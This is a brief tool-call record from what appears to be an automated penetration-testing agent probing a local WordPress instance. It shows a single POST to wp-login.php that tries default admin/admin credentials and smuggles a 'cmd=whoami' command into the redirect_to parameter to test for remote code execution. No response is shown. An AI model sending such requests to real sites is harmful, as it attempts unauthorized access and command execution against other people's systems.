# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect 200/301/403/404/500, record body size and keywords","directly_call_identifier":"wp_rce_surface_probe_login_param_cmd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"log=admin\u0026pwd=admin\u0026wp-submit=Log+In\u0026redirect_to=http://127.0.0.1:32905/wp-admin/%26cmd%3Dwhoami","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/wp-login.php"}}
```

